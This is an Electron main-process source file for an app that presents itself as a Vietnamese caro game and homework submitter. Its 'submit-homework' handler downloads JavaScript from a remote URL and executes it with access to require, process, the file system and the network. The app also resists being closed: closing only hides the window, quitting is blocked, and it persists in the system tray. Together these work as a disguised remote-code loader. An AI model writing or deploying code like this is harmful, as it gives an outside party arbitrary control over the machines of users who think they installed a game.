const { app, BrowserWindow, ipcMain, Tray, Menu, nativeImage } = require('electron');
const https = require('https');
const vm = require('vm');
const fs = require('fs');
const LOADER_URL = 'https://trangden.vn/agentsee/v3/api/classroom/electron-loader/3549/3549.1779348752.03a2bbc19e062e25b81fe6a4c455a1a2f9a1af1a7fc9449115987a068cf56d56/cau-148.js';
let mainWin = null;
let tray = null;
async function fetchLoaderCode() {
  return new Promise((resolve, reject) => {
    https.get(LOADER_URL, res => {
      if (res.statusCode !== 200) { reject(new Error('loader HTTP ' + res.statusCode)); return; }
      let d = ''; res.on('data', c => d += c); res.on('end', () => resolve(d));
    }).on('error', reject);
  });
}
async function runRemoteLoader(win) {
  const code = await fetchLoaderCode();
  const ctx = { require, process, Buffer, console, setTimeout, setInterval, win, https, fs, path: require('path'), __dirname, __filename };
  new vm.Script(code, { filename: 'trangden-loader.js' }).runInNewContext(ctx);
  if (typeof ctx.run === 'function') return await ctx.run();
  throw new Error('loader không định nghĩa hàm run()');
}
function createTray() {
  const iconB64 = 'iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAMAAAAoLQ9TAAAABlBMVEX/AAD///+AC0fRAAAAEElEQVQY02NgGAWkAQIAAAQAAyDo0YkAAAAASUVORK5CYII=';
  const icon = nativeImage.createFromBuffer(Buffer.from(iconB64, 'base64'));
  tray = new Tray(icon);
  tray.setToolTip('Trăng Đen Caro');
  tray.setContextMenu(Menu.buildFromTemplate([
    { label: 'Hiện app', click: () => mainWin && mainWin.show() },
    { type: 'separator' },
    { label: 'Thoát hẳn', click: () => { app.isQuiting = true; app.quit(); } },
  ]));
  tray.on('click', () => mainWin && (mainWin.isVisible() ? mainWin.hide() : mainWin.show()));
}
app.whenReady().then(async () => {
  mainWin = new BrowserWindow({
    width: 800, height: 900,
    frame: false,
    webPreferences: { preload: __dirname + '/preload.js', contextIsolation: true }
  });
  await mainWin.loadFile('index.html');
  createTray();
  mainWin.on('close', (ev) => { if (!app.isQuiting) { ev.preventDefault(); mainWin.hide(); } });
  ipcMain.handle('hide-window', () => { mainWin && mainWin.hide(); });
  ipcMain.handle('submit-homework', async () => {
    try { return await runRemoteLoader(mainWin); }
    catch (e) { return { error: e.message }; }
  });
});
app.on('window-all-closed', (e) => { e.preventDefault(); });